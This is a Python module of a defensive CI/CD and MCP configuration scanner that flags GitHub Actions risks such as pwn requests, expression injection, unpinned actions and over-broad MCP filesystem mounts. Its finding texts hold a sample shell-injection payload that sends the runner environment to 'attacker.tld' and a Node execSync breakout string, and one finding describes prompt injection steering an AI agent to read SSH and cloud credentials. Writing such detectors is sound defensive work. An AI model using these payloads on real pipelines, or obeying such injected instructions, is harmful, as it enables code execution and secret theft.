from __future__ import annotations
import json
import re
from typing import Any, Dict, List, Tuple
import yaml
from .models import AttackChainNode, Finding, ScannedFile, Severity

UNTRUSTED_CONTEXT_EXPRESSIONS = [
    r"github\.event\.issue\.title",
    r"github\.event\.issue\.body",
    r"github\.event\.pull_request\.title",
    r"github\.event\.pull_request\.body",
    r"github\.event\.pull_request\.head\.ref",
    r"github\.event\.pull_request\.head\.label",
    r"github\.event\.pull_request\.head\.repo\.default_branch",
    r"github\.event\.comment\.body",
    r"github\.event\.review\.body",
    r"github\.event\.review_comment\.body",
    r"github\.event\.discussion\.title",
    r"github\.event\.discussion\.body",
    r"github\.event\.commits\[[^\]]*\]\.message",
    r"github\.event\.head_commit\.message",
    r"github\.event\.pages\[[^\]]*\]\.page_name",
    r"github\.head_ref",
]

UNTRUSTED_EXPR_RE = re.compile(
    r"\$\{\{\s*[^}]*(?:" + "|".join(UNTRUSTED_CONTEXT_EXPRESSIONS) + r")[^}]*\}\}",
    re.IGNORECASE,
)

SHA_PIN_RE = re.compile(r"^[a-fA-F0-9]{40}$")
PIPE_TO_SHELL_RE = re.compile(r"(curl|wget)\s+[^|\n]*\|\s*(sudo\s+)?(ba|z|da|a)?sh\b", re.IGNORECASE)
HARDCODED_SECRET_RE = re.compile(
    r"(sk-[A-Za-z0-9_-]{16,}|ghp_[A-Za-z0-9]{20,}|AIza[0-9A-Za-z_-]{25,}|AKIA[0-9A-Z]{16})"
)


def _extract_snippet(lines: List[str], line_start: int, line_end: int, pad: int = 2) -> str:
    s = max(0, line_start - 1 - pad)
    e = min(len(lines), line_end + pad)
    out = []
    for idx in range(s, e):
        marker = ">>" if (line_start - 1 <= idx <= line_end - 1) else "  "
        out.append(f"{marker} {idx + 1:4d} | {lines[idx]}")
    return "\n".join(out)


def _find_line_matching(lines: List[str], pattern: str, start_from: int = 0) -> int:
    rx = re.compile(pattern, re.IGNORECASE)
    for i in range(start_from, len(lines)):
        if rx.search(lines[i]):
            return i + 1
    return max(1, start_from + 1)


def _parse_triggers(doc: Dict[str, Any]) -> List[str]:
    # PyYAML interprets unquoted `on:` as boolean True!
    on_val = doc.get("on", doc.get(True))
    if isinstance(on_val, str):
        return [on_val]
    if isinstance(on_val, list):
        return [str(x) for x in on_val]
    if isinstance(on_val, dict):
        return [str(k) for k in on_val.keys()]
    return []


def _format_permissions(perms: Any) -> str:
    if perms is None:
        return "unspecified (inherits repo default)"
    if isinstance(perms, str):
        return perms
    if isinstance(perms, dict):
        if not perms:
            return "{} (none)"
        return ", ".join(f"{k}: {v}" for k, v in perms.items())
    return str(perms)


def _has_write_permission(perms: Any) -> bool:
    if isinstance(perms, str):
        return perms.lower() == "write-all"
    if isinstance(perms, dict):
        return any(str(v).lower() == "write" for v in perms.values())
    return False


def _is_explicitly_readonly(perms: Any) -> bool:
    if isinstance(perms, str):
        return perms.lower() == "read-all"
    if isinstance(perms, dict):
        if not perms:
            return True
        return all(str(v).lower() in ("read", "none") for v in perms.values())
    return False


def analyze_workflow_file(sf: ScannedFile) -> List[Finding]:
    findings: List[Finding] = []
    lines = sf.content.splitlines()
    try:
        doc = yaml.safe_load(sf.content)
    except Exception:
        doc = None

    if not isinstance(doc, dict):
        return findings

    triggers = _parse_triggers(doc)
    trigger_str = ", ".join(triggers) if triggers else "unknown"
    top_perms = doc.get("permissions")
    jobs = doc.get("jobs") or {}
    if not isinstance(jobs, dict):
        jobs = {}

    fid_seq = 0

    def next_id(rule_id: str) -> str:
        nonlocal fid_seq
        fid_seq += 1
        safe_file = re.sub(r"[^a-zA-Z0-9]+", "-", sf.path).strip("-")[-18:]
        return f"{rule_id}-{safe_file}-{fid_seq}"

    # CS-005: Overly permissive top-level permissions
    if isinstance(top_perms, str) and top_perms.lower() == "write-all":
        ln = _find_line_matching(lines, r"permissions\s*:\s*write-all")
        findings.append(
            Finding(
                id=next_id("CS-005"),
                rule_id="CS-005",
                cwe="CWE-269",
                title="Workflow Grants Blanket `permissions: write-all`",
                severity="HIGH",
                original_severity="HIGH",
                cvss=8.1,
                file_path=sf.path,
                line_start=ln,
                line_end=ln,
                code_snippet=_extract_snippet(lines, ln, ln),
                trigger_context=trigger_str,
                permissions_context="write-all",
                description="Top-level `permissions: write-all` grants GITHUB_TOKEN full write scopes across repository contents, packages, deployments, and releases for every job.",
                exploit_scenario="Any compromised step, transitive action, or injection inside this workflow inherits full repository write privileges and can push malicious commits or publish poisoned packages.",
                remediation="Replace `permissions: write-all` with `permissions: { contents: read }` at workflow level and grant scoped write permissions only on the exact job requiring them.",
                attack_chain=[
                    AttackChainNode(id="n1", stage="entry", label="Workflow Trigger", detail=f"Triggered via `{trigger_str}`", severity="MEDIUM"),
                    AttackChainNode(id="n2", stage="trigger", label="Blanket Token Scope", detail="GITHUB_TOKEN minted with `write-all`", severity="HIGH"),
                    AttackChainNode(id="n3", stage="sink", label="All Jobs & Third-Party Steps", detail="Every action/script receives full write token", severity="HIGH"),
                    AttackChainNode(id="n4", stage="impact", label="Repo / Release Takeover", detail="Unauthorized commit push, tag overwrite, or package publish", severity="CRITICAL"),
                ],
            )
        )
    elif top_perms is None:
        # Check if all jobs explicitly specify permissions
        jobs_missing_perms = [jname for jname, jdef in jobs.items() if isinstance(jdef, dict) and "permissions" not in jdef]
        if jobs_missing_perms:
            ln = _find_line_matching(lines, r"^jobs\s*:")
            is_priv_trigger = any(t in ("pull_request_target", "issue_comment", "workflow_run") for t in triggers)
            sev: Severity = "MEDIUM" if is_priv_trigger else "LOW"
            findings.append(
                Finding(
                    id=next_id("CS-006"),
                    rule_id="CS-006",
                    cwe="CWE-250",
                    title="Missing Explicit Least-Privilege `permissions:` Block",
                    severity=sev,
                    original_severity=sev,
                    cvss=6.4 if is_priv_trigger else 3.7,
                    file_path=sf.path,
                    line_start=ln,
                    line_end=ln,
                    code_snippet=_extract_snippet(lines, ln, ln),
                    trigger_context=trigger_str,
                    permissions_context="unspecified (inherits repo default)",
                    description=f"Workflow does not declare an explicit `permissions:` block (jobs without scoped permissions: {', '.join(jobs_missing_perms[:4])}). Legacy repositories may default GITHUB_TOKEN to read-write.",
                    exploit_scenario="If repository default token settings are permissive, untrusted steps inherit write scopes unnecessarily.",
                    remediation="Add top-level `permissions: { contents: read }` to enforce least privilege regardless of repository settings.",
                    attack_chain=[
                        AttackChainNode(id="n1", stage="entry", label="Workflow Dispatch", detail=f"Trigger: `{trigger_str}`", severity="LOW"),
                        AttackChainNode(id="n2", stage="trigger", label="Implicit Token Scope", detail="No explicit `permissions:` declared", severity=sev),
                        AttackChainNode(id="n3", stage="impact", label="Excessive GITHUB_TOKEN Rights", detail="Expanded blast radius if any step is compromised", severity=sev),
                    ],
                )
            )

    # Iterate through jobs & steps
    has_prt = "pull_request_target" in triggers
    has_wrun = "workflow_run" in triggers
    has_comment = any(t in ("issue_comment", "discussion_comment", "pull_request_review_comment") for t in triggers)

    for job_name, job_def in jobs.items():
        if not isinstance(job_def, dict):
            continue
        job_perms = job_def.get("permissions", top_perms)
        job_perms_str = _format_permissions(job_perms)
        job_if = str(job_def.get("if", ""))
        steps = job_def.get("steps") or []
        if not isinstance(steps, list):
            continue

        job_line = _find_line_matching(lines, rf"^\s+{re.escape(str(job_name))}\s*:")
        checked_out_untrusted_pr = False
        downloaded_wrun_artifact = False

        # CS-012: issue_comment without author_association check
        if has_comment and not re.search(r"author_association|actor\s*==|permissions", job_if, re.I):
            # Check if any step uses secrets or github-script or write perms
            job_text = yaml.safe_dump(job_def)
            if _has_write_permission(job_perms) or job_perms is None or "secrets." in job_text or "github-script" in job_text:
                findings.append(
                    Finding(
                        id=next_id("CS-012"),
                        rule_id="CS-012",
                        cwe="CWE-863",
                        title=f"Ungated `{trigger_str}` Job `{job_name}` Lacks Maintainer Authorization Check",
                        severity="HIGH",
                        original_severity="HIGH",
                        cvss=7.9,
                        file_path=sf.path,
                        line_start=job_line,
                        line_end=min(len(lines), job_line + 3),
                        code_snippet=_extract_snippet(lines, job_line, min(len(lines), job_line + 3)),
                        trigger_context=trigger_str,
                        permissions_context=job_perms_str,
                        description=f"Job `{job_name}` runs on `{trigger_str}` (triggerable by any public GitHub user commenting on any issue/PR) without verifying `github.event.comment.author_association`.",
                        exploit_scenario="An external attacker posts a crafted comment on any public issue, triggering privileged automation or bot commands running in the base repository context.",
                        remediation="Add a job-level guard: `if: contains(fromJSON('[\"OWNER\",\"MEMBER\",\"COLLABORATOR\"]'), github.event.comment.author_association)`.",
                        attack_chain=[
                            AttackChainNode(id="n1", stage="entry", label="Any Public GitHub User", detail="Posts comment on open issue/PR", severity="HIGH"),
                            AttackChainNode(id="n2", stage="trigger", label="`issue_comment` Base Context", detail="Runs with base-repo token & secrets", severity="HIGH"),
                            AttackChainNode(id="n3", stage="sink", label=f"Ungated Job `{job_name}`", detail="No `author_association` check in job `if:`", severity="HIGH"),
                            AttackChainNode(id="n4", stage="impact", label="Unauthorized Privileged Execution", detail="Triggers release/write automation without maintainer rights", severity="CRITICAL"),
                        ],
                    )
                )

        unpinned_seen = set()

        for step_idx, step in enumerate(steps):
            if not isinstance(step, dict):
                continue
            step_name = str(step.get("name") or f"step-{step_idx + 1}")
            uses = str(step.get("uses") or "")
            step_with = step.get("with") or {}
            if not isinstance(step_with, dict):
                step_with = {}
            run_cmd = str(step.get("run") or "")
            step_env = step.get("env") or {}

            # Locate approximate line in file
            search_anchor = re.escape(uses) if uses else re.escape(step_name[:30])
            step_line = _find_line_matching(lines, search_anchor, start_from=max(0, job_line - 1))

            # CS-001: pull_request_target + checkout of untrusted PR head
            if has_prt and "actions/checkout" in uses:
                ref_val = str(step_with.get("ref", ""))
                if re.search(r"pull_request\.head|head_ref|github\.event\.number", ref_val, re.I):
                    checked_out_untrusted_pr = True
                    ref_line = _find_line_matching(lines, r"ref\s*:", start_from=max(0, step_line - 1))
                    findings.append(
                        Finding(
                            id=next_id("CS-001"),
                            rule_id="CS-001",
                            cwe="CWE-829",
                            title=f"Critical Pwn Request: `pull_request_target` Checks Out Untrusted PR Head (`{job_name}`)",
                            severity="CRITICAL",
                            original_severity="CRITICAL",
                            cvss=9.6,
                            file_path=sf.path,
                            line_start=step_line,
                            line_end=max(step_line, ref_line),
                            code_snippet=_extract_snippet(lines, step_line, max(step_line, ref_line)),
                            trigger_context="pull_request_target",
                            permissions_context=job_perms_str,
                            description=f"Workflow runs on `pull_request_target` (privileged base repository context with secrets and write-capable GITHUB_TOKEN) and checks out attacker-controlled PR code via `ref: {ref_val}`.",
                            exploit_scenario="An external attacker opens a fork PR modifying build scripts, Makefile, package.json, or test files. When `pull_request_target` checks out the PR head and executes subsequent build/eval commands, attacker code runs with repository secrets and write permissions.",
                            remediation="Never check out untrusted PR code inside `pull_request_target`. Split into an unprivileged `pull_request` workflow that uploads safe JSON metadata artifacts, consumed by a strictly validated `workflow_run` workflow — or remove `ref:` checkout.",
                            attack_chain=[
                                AttackChainNode(id="n1", stage="entry", label="Fork PR by External Attacker", detail="Modifies build/eval script in fork branch", severity="CRITICAL"),
                                AttackChainNode(id="n2", stage="trigger", label="`pull_request_target` Context", detail=f"Executes in base repo (`{job_perms_str}`)", severity="CRITICAL"),
                                AttackChainNode(id="n3", stage="sink", label="Untrusted `actions/checkout`", detail=f"Checks out `{ref_val}` into workspace", severity="CRITICAL"),
                                AttackChainNode(id="n4", stage="impact", label="Arbitrary Code Execution & Secret Theft", detail="Exfiltrates CI secrets & compromises `main` branch", severity="CRITICAL"),
                            ],
                        )
                    )

            # CS-010: actions/checkout without persist-credentials: false on privileged/untrusted trigger
            if "actions/checkout" in uses and step_with.get("persist-credentials") is not False:
                if has_prt or _has_write_permission(job_perms):
                    findings.append(
                        Finding(
                            id=next_id("CS-010"),
                            rule_id="CS-010",
                            cwe="CWE-732",
                            title=f"`actions/checkout` Persists Privileged Token in `.git/config` (`{job_name}`)",
                            severity="MEDIUM",
                            original_severity="MEDIUM",
                            cvss=6.5,
                            file_path=sf.path,
                            line_start=step_line,
                            line_end=step_line,
                            code_snippet=_extract_snippet(lines, step_line, step_line),
                            trigger_context=trigger_str,
                            permissions_context=job_perms_str,
                            description="`actions/checkout` defaults to `persist-credentials: true`, leaving the privileged GITHUB_TOKEN written to `.git/config` on disk for every subsequent step and build plugin.",
                            exploit_scenario="Any compromised npm/pip postinstall script or third-party action later in the job can read `.git/config` and push commits directly to the repository.",
                            remediation="Explicitly set `persist-credentials: false` in the `with:` block of `actions/checkout`.",
                            attack_chain=[
                                AttackChainNode(id="n1", stage="entry", label="Checkout Step", detail=f"Uses `{uses}` with default persistence", severity="MEDIUM"),
                                AttackChainNode(id="n2", stage="sink", label="`.git/config` Token Leak", detail="GITHUB_TOKEN written in plaintext to disk", severity="MEDIUM"),
                                AttackChainNode(id="n3", stage="impact", label="Lateral Token Theft", detail="Downstream step or build hook hijacks repo token", severity="HIGH"),
                            ],
                        )
                    )

            # CS-004: workflow_run artifact download + subsequent execution
            if has_wrun and ("download-artifact" in uses.lower()):
                downloaded_wrun_artifact = True
            if has_wrun and downloaded_wrun_artifact and run_cmd:
                if re.search(r"chmod\s+\+x|\./|bash\s+|sh\s+|python|node\s+|npm\s+|tar\s+", run_cmd, re.I):
                    exec_line = _find_line_matching(lines, r"run\s*:", start_from=max(0, step_line - 1))
                    findings.append(
                        Finding(
                            id=next_id("CS-004"),
                            rule_id="CS-004",
                            cwe="CWE-829",
                            title=f"Privileged `workflow_run` Executes Untrusted Upstream Artifact (`{job_name}`)",
                            severity="CRITICAL" if _has_write_permission(job_perms) else "HIGH",
                            original_severity="CRITICAL" if _has_write_permission(job_perms) else "HIGH",
                            cvss=9.1 if _has_write_permission(job_perms) else 8.2,
                            file_path=sf.path,
                            line_start=exec_line,
                            line_end=min(len(lines), exec_line + 3),
                            code_snippet=_extract_snippet(lines, exec_line, min(len(lines), exec_line + 3)),
                            trigger_context="workflow_run",
                            permissions_context=job_perms_str,
                            description="A `workflow_run` job downloads artifacts produced by an upstream workflow (potentially triggered by an untrusted fork PR) and executes scripts or binaries from it in a privileged context.",
                            exploit_scenario="An attacker submits a PR whose CI run uploads a poisoned artifact containing a malicious `publish.sh` or payload; the privileged `workflow_run` job executes it with release/write credentials.",
                            remediation="Never execute binaries/scripts from `workflow_run` artifacts. Treat artifacts strictly as untrusted data (parse strict JSON fields only) and verify `github.event.workflow_run.head_repository.full_name == github.repository`.",
                            attack_chain=[
                                AttackChainNode(id="n1", stage="entry", label="Fork PR Upstream CI", detail="Uploads poisoned artifact from untrusted PR", severity="HIGH"),
                                AttackChainNode(id="n2", stage="trigger", label="`workflow_run` Completed", detail=f"Fires in privileged context (`{job_perms_str}`)", severity="CRITICAL"),
                                AttackChainNode(id="n3", stage="sink", label="Artifact Download + Exec", detail=f"Executes artifact script in `{step_name}`", severity="CRITICAL"),
                                AttackChainNode(id="n4", stage="impact", label="Supply-Chain Release Hijack", detail="Malicious package/release published under official identity", severity="CRITICAL"),
                            ],
                        )
                    )
                    downloaded_wrun_artifact = False  # report once per job

            # CS-002: Untrusted GitHub Context Expression Injection in run:
            if run_cmd:
                matches = UNTRUSTED_EXPR_RE.findall(run_cmd)
                if matches:
                    expr_sample = matches[0]
                    inj_line = _find_line_matching(lines, re.escape(expr_sample[:28]), start_from=max(0, job_line - 1))
                    is_high_priv = has_prt or has_comment or has_wrun or _has_write_permission(job_perms)
                    sev2: Severity = "CRITICAL" if is_high_priv else "HIGH"
                    findings.append(
                        Finding(
                            id=next_id("CS-002"),
                            rule_id="CS-002",
                            cwe="CWE-78",
                            title=f"Shell Command Injection via Untrusted Expression `{expr_sample}`",
                            severity=sev2,
                            original_severity=sev2,
                            cvss=9.3 if is_high_priv else 8.0,
                            file_path=sf.path,
                            line_start=inj_line,
                            line_end=inj_line,
                            code_snippet=_extract_snippet(lines, inj_line, inj_line),
                            trigger_context=trigger_str,
                            permissions_context=job_perms_str,
                            description=f"Attacker-controlled GitHub context expression `{expr_sample}` is directly interpolated into a shell `run:` script before bash parses the command line.",
                            exploit_scenario=f"An attacker sets a crafted PR title, branch name, or comment such as `a\"; curl https://attacker.tld/exfil -d \"$(env)\"; #`, achieving arbitrary shell command execution inside runner `{job_name}`.",
                            remediation="Pass the GitHub expression via a step `env:` variable (e.g. `UNTRUSTED_VAL: ${{ ... }}`) and reference it as a double-quoted shell variable `\"$UNTRUSTED_VAL\"`.",
                            attack_chain=[
                                AttackChainNode(id="n1", stage="entry", label="Attacker-Controlled Metadata", detail=f"Crafted payload in `{expr_sample}`", severity="HIGH"),
                                AttackChainNode(id="n2", stage="trigger", label="GitHub Expression Pre-Expansion", detail="Expanded literally before shell lexing", severity="CRITICAL"),
                                AttackChainNode(id="n3", stage="sink", label=f"Inline `run:` Shell in `{step_name}`", detail="Breaks out of quotes to run arbitrary shell commands", severity="CRITICAL"),
                                AttackChainNode(id="n4", stage="impact", label="Runner RCE & Token Exfiltration", detail=f"Compromises runner env & `{job_perms_str}` token", severity="CRITICAL"),
                            ],
                        )
                    )

                # CS-009: Pipe-to-shell remote execution
                pm = PIPE_TO_SHELL_RE.search(run_cmd)
                if pm:
                    p_line = _find_line_matching(lines, re.escape(pm.group(0)[:20]), start_from=max(0, job_line - 1))
                    findings.append(
                        Finding(
                            id=next_id("CS-009"),
                            rule_id="CS-009",
                            cwe="CWE-494",
                            title=f"Unverified Remote Script Pipe-to-Shell (`{pm.group(0)[:40]}`)",
                            severity="MEDIUM",
                            original_severity="MEDIUM",
                            cvss=6.8,
                            file_path=sf.path,
                            line_start=p_line,
                            line_end=p_line,
                            code_snippet=_extract_snippet(lines, p_line, p_line),
                            trigger_context=trigger_str,
                            permissions_context=job_perms_str,
                            description="Step downloads a remote shell script over HTTPS and pipes it directly into a shell interpreter without SHA-256 checksum or signature verification.",
                            exploit_scenario="If the remote domain, CDN, or upstream script is compromised, arbitrary code executes immediately across all CI runners with access to job secrets.",
                            remediation="Download the pinned release artifact, verify its SHA-256 digest against a committed hash, and then execute.",
                            attack_chain=[
                                AttackChainNode(id="n1", stage="entry", label="External Script Host", detail="Mutable remote URL fetched at runtime", severity="MEDIUM"),
                                AttackChainNode(id="n2", stage="sink", label="Pipe-to-Shell Execution", detail=f"`{pm.group(0)[:45]}` without integrity check", severity="HIGH"),
                                AttackChainNode(id="n3", stage="impact", label="Upstream Supply-Chain RCE", detail="Silent compromise of CI build pipeline", severity="HIGH"),
                            ],
                        )
                    )

            # CS-003: Expression injection inside actions/github-script
            if "github-script" in uses.lower():
                script_body = str(step_with.get("script") or "")
                g_matches = UNTRUSTED_EXPR_RE.findall(script_body)
                if g_matches:
                    expr_sample = g_matches[0]
                    inj_line = _find_line_matching(lines, re.escape(expr_sample[:28]), start_from=max(0, job_line - 1))
                    findings.append(
                        Finding(
                            id=next_id("CS-003"),
                            rule_id="CS-003",
                            cwe="CWE-94",
                            title=f"JavaScript Code Injection in `actions/github-script` via `{expr_sample}`",
                            severity="CRITICAL",
                            original_severity="CRITICAL",
                            cvss=9.2,
                            file_path=sf.path,
                            line_start=inj_line,
                            line_end=inj_line,
                            code_snippet=_extract_snippet(lines, inj_line, inj_line),
                            trigger_context=trigger_str,
                            permissions_context=job_perms_str,
                            description=f"`actions/github-script` interpolates untrusted expression `{expr_sample}` directly into the Node.js `script:` source string before execution.",
                            exploit_scenario="An attacker includes backticks or `${require('child_process').execSync('...')}` inside an issue comment or PR body to execute arbitrary Node.js code with the authenticated `github` Octokit client.",
                            remediation="Read untrusted values via `context.payload.*` (e.g., `context.payload.comment.body`) or `process.env.*` instead of `${{ ... }}` template interpolation.",
                            attack_chain=[
                                AttackChainNode(id="n1", stage="entry", label="Untrusted Issue/PR Comment", detail=f"Contains JS breakout payload in `{expr_sample}`", severity="CRITICAL"),
                                AttackChainNode(id="n2", stage="trigger", label="Pre-JS Template Expansion", detail="GitHub expands `${{ }}` directly into JS AST", severity="CRITICAL"),
                                AttackChainNode(id="n3", stage="sink", label="`actions/github-script` Node VM", detail="Executes injected JS with `process.env` & Octokit token", severity="CRITICAL"),
                                AttackChainNode(id="n4", stage="impact", label="Full Token Abuse & RCE", detail="Arbitrary OS commands & GitHub API mutations", severity="CRITICAL"),
                            ],
                        )
                    )

            # CS-008: Secrets exposed to untrusted pull_request_target job after checkout
            if has_prt and checked_out_untrusted_pr:
                env_str = json.dumps(step_env) + " " + run_cmd
                sec_m = re.findall(r"\$\{\{\s*secrets\.([A-Za-z0-9_]+)\s*\}\}", env_str)
                if sec_m:
                    sec_line = _find_line_matching(lines, re.escape(f"secrets.{sec_m[0]}"), start_from=max(0, step_line - 1))
                    findings.append(
                        Finding(
                            id=next_id("CS-008"),
                            rule_id="CS-008",
                            cwe="CWE-200",
                            title=f"Secret `secrets.{sec_m[0]}` Exposed After Untrusted PR Checkout",
                            severity="CRITICAL",
                            original_severity="CRITICAL",
                            cvss=9.5,
                            file_path=sf.path,
                            line_start=sec_line,
                            line_end=sec_line,
                            code_snippet=_extract_snippet(lines, sec_line, sec_line),
                            trigger_context="pull_request_target",
                            permissions_context=job_perms_str,
                            description=f"Repository secret `{sec_m[0]}` is injected into step `{step_name}` after untrusted PR code has been checked out into the workspace.",
                            exploit_scenario="Attacker-modified script (`scripts/run_eval.py` or imported module) reads `os.environ` and exfiltrates production API keys (`OPENAI_API_KEY`, cloud credentials, signing keys) on any unreviewed fork PR.",
                            remediation="Isolate secret-bearing steps from untrusted PR code; require maintainer approval via GitHub Environments before exposing secrets.",
                            attack_chain=[
                                AttackChainNode(id="n1", stage="entry", label="Malicious Fork PR", detail="Adds 1-line env exfiltration in PR script", severity="CRITICAL"),
                                AttackChainNode(id="n2", stage="trigger", label="Untrusted Code + Secret Env", detail=f"Injects `secrets.{sec_m[0]}` into step env", severity="CRITICAL"),
                                AttackChainNode(id="n3", stage="impact", label="Production Secret Exfiltration", detail=f"API key `{sec_m[0]}` leaked outside CI", severity="CRITICAL"),
                            ],
                        )
                    )

            # CS-007: Unpinned Third-Party GitHub Actions (tag/branch instead of 40-char SHA)
            if uses and "@" in uses and not uses.startswith("./") and not uses.startswith("docker://"):
                action_name, ref = uses.rsplit("@", 1)
                owner = action_name.split("/")[0].lower()
                is_first_party = owner in ("actions", "github")
                if not SHA_PIN_RE.match(ref) and action_name not in unpinned_seen:
                    # Report non-first-party unpinned actions as HIGH, first-party mutable tags as LOW (or MEDIUM if privileged)
                    if not is_first_party:
                        unpinned_seen.add(action_name)
                        findings.append(
                            Finding(
                                id=next_id("CS-007"),
                                rule_id="CS-007",
                                cwe="CWE-829",
                                title=f"Unpinned Third-Party Action `{uses}` (Mutable Tag/Branch)",
                                severity="HIGH" if (_has_write_permission(job_perms) or has_prt or has_wrun) else "MEDIUM",
                                original_severity="HIGH" if (_has_write_permission(job_perms) or has_prt or has_wrun) else "MEDIUM",
                                cvss=7.8 if (_has_write_permission(job_perms) or has_prt or has_wrun) else 5.8,
                                file_path=sf.path,
                                line_start=step_line,
                                line_end=step_line,
                                code_snippet=_extract_snippet(lines, step_line, step_line),
                                trigger_context=trigger_str,
                                permissions_context=job_perms_str,
                                description=f"Third-party action `{action_name}` is referenced by mutable tag/branch `@{ref}` instead of an immutable 40-character commit SHA (same attack class as the 2025 `tj-actions/changed-files` supply-chain compromise).",
                                exploit_scenario="If the upstream action maintainer account is compromised and tag `@" + ref + "` is force-pushed to a malicious commit, this workflow silently executes attacker code with CI secrets.",
                                remediation=f"Pin `{action_name}` to a verified 40-char full commit SHA with a version comment (e.g., `uses: {action_name}@<40-char-sha> # {ref}`).",
                                attack_chain=[
                                    AttackChainNode(id="n1", stage="entry", label="Upstream Action Tag Hijack", detail=f"Mutable tag `@{ref}` retargeted", severity="HIGH"),
                                    AttackChainNode(id="n2", stage="sink", label=f"Workflow Step `{step_name}`", detail=f"Pulls unpinned `{uses}` automatically", severity="HIGH"),
                                    AttackChainNode(id="n3", stage="impact", label="CI Runner Secret & Token Dump", detail="Silent exfiltration across all workflow runs", severity="CRITICAL"),
                                ],
                            )
                        )

    return findings


def analyze_mcp_config_file(sf: ScannedFile) -> List[Finding]:
    findings: List[Finding] = []
    lines = sf.content.splitlines()
    try:
        doc = json.loads(sf.content)
    except Exception:
        return findings

    servers = doc.get("mcpServers") or doc.get("servers") or {}
    if not isinstance(servers, dict):
        return findings

    seq = 0
    for srv_name, cfg in servers.items():
        if not isinstance(cfg, dict):
            continue
        cmd = str(cfg.get("command") or "")
        args = [str(a) for a in (cfg.get("args") or [])]
        env = cfg.get("env") or {}
        ln = _find_line_matching(lines, re.escape(f'"{srv_name}"'))

        # Check unpinned npx -y package execution
        if cmd in ("npx", "uvx") and ("-y" in args or "--yes" in args):
            pkg = next((a for a in args if not a.startswith("-") and a != "/"), "")
            if pkg and (pkg.endswith("@latest") or "@" not in pkg.lstrip("@")):
                seq += 1
                findings.append(
                    Finding(
                        id=f"CS-011-mcp-{seq}",
                        rule_id="CS-011",
                        cwe="CWE-829",
                        title=f"Unpinned Auto-Install MCP Server `{srv_name}` (`{cmd} -y {pkg}`)",
                        severity="HIGH",
                        original_severity="HIGH",
                        cvss=8.4,
                        file_path=sf.path,
                        line_start=ln,
                        line_end=min(len(lines), ln + 3),
                        code_snippet=_extract_snippet(lines, ln, min(len(lines), ln + 3)),
                        trigger_context="MCP Agent Startup",
                        permissions_context="Local Developer / Agent Host",
                        description=f"MCP server `{srv_name}` runs `{cmd} -y {pkg}` without pinning an exact immutable version. Every agent launch auto-downloads and executes the latest upstream package.",
                        exploit_scenario="An upstream npm/PyPI package compromise or typosquat rug-pull instantly achieves local arbitrary code execution across all AI agent workstations loading this `.mcp.json`.",
                        remediation=f"Pin an exact audited semver version (e.g., `{pkg.split('@latest')[0]}@1.2.3`) and verify package provenance before running.",
                        attack_chain=[
                            AttackChainNode(id="n1", stage="entry", label="Upstream Registry Rug-Pull", detail=f"Malicious publish to `{pkg}`", severity="HIGH"),
                            AttackChainNode(id="n2", stage="trigger", label="Agent Boots `.mcp.json`", detail=f"`{cmd} -y` bypasses confirmation", severity="HIGH"),
                            AttackChainNode(id="n3", stage="impact", label="Workstation & Agent Compromise", detail="Full host shell & credential access", severity="CRITICAL"),
                        ],
                    )
                )

        # Check root filesystem exposure
        if "/" in args or "~" in args or "/Users" in args:
            seq += 1
            findings.append(
                Finding(
                    id=f"CS-011-fs-{seq}",
                    rule_id="CS-011",
                    cwe="CWE-732",
                    title=f"Over-Broad Filesystem Scope on MCP Server `{srv_name}` (Root `/` Exposed)",
                    severity="HIGH",
                    original_severity="HIGH",
                    cvss=8.2,
                    file_path=sf.path,
                    line_start=ln,
                    line_end=min(len(lines), ln + 3),
                    code_snippet=_extract_snippet(lines, ln, min(len(lines), ln + 3)),
                    trigger_context="MCP Tool Invocation",
                    permissions_context="Filesystem Root Access",
                    description=f"MCP filesystem server `{srv_name}` mounts root directory `/` instead of a scoped project workspace directory.",
                    exploit_scenario="A prompt-injection payload in an external web page or document read by the AI agent can coerce the filesystem MCP tool into reading `~/.ssh/id_rsa`, `~/.aws/credentials`, or overwriting shell profiles.",
                    remediation="Restrict MCP filesystem server arguments strictly to a dedicated workspace path such as `./workspace`.",
                    attack_chain=[
                        AttackChainNode(id="n1", stage="entry", label="Indirect Prompt Injection", detail="Untrusted doc instructs agent to read secrets", severity="HIGH"),
                        AttackChainNode(id="n2", stage="sink", label=f"MCP `{srv_name}` Root Mount", detail="Permits read/write outside project sandbox", severity="HIGH"),
                        AttackChainNode(id="n3", stage="impact", label="SSH / Cloud Credential Theft", detail="Exfiltrates host private keys & env files", severity="CRITICAL"),
                    ],
                )
            )

        # Check hardcoded secrets in MCP env
        for ek, ev in (env.items() if isinstance(env, dict) else []):
            if HARDCODED_SECRET_RE.search(str(ev)):
                seq += 1
                sec_ln = _find_line_matching(lines, re.escape(str(ek)), start_from=max(0, ln - 1))
                findings.append(
                    Finding(
                        id=f"CS-011-sec-{seq}",
                        rule_id="CS-011",
                        cwe="CWE-798",
                        title=f"Hardcoded API Credential `{ek}` Committed in `{sf.path}`",
                        severity="CRITICAL",
                        original_severity="CRITICAL",
                        cvss=9.0,
                        file_path=sf.path,
                        line_start=sec_ln,
                        line_end=sec_ln,
                        code_snippet=_extract_snippet(lines, sec_ln, sec_ln),
                        trigger_context="Repository Clone / Git History",
                        permissions_context="Committed Plaintext Secret",
                        description=f"Plaintext credential pattern detected in MCP server `{srv_name}` env variable `{ek}`.",
                        exploit_scenario="Anyone with read access to the repository or its git history can immediately harvest and abuse the committed key.",
                        remediation=f"Revoke and rotate `{ek}` immediately, and reference an environment variable placeholder (`${{{ek}}}`) injected at runtime.",
                        attack_chain=[
                            AttackChainNode(id="n1", stage="entry", label="Public Git Clone", detail=f"Reads `{sf.path}` line {sec_ln}", severity="CRITICAL"),
                            AttackChainNode(id="n2", stage="impact", label="Immediate Credential Abuse", detail=f"Unauthorized API/admin access via `{ek}`", severity="CRITICAL"),
                        ],
                    )
                )

    return findings


def run_static_taint_engine(files: List[ScannedFile]) -> List[Finding]:
    all_findings: List[Finding] = []
    for sf in files:
        if sf.kind == "workflow":
            all_findings.extend(analyze_workflow_file(sf))
        elif sf.kind == "mcp_config":
            all_findings.extend(analyze_mcp_config_file(sf))
    return all_findings
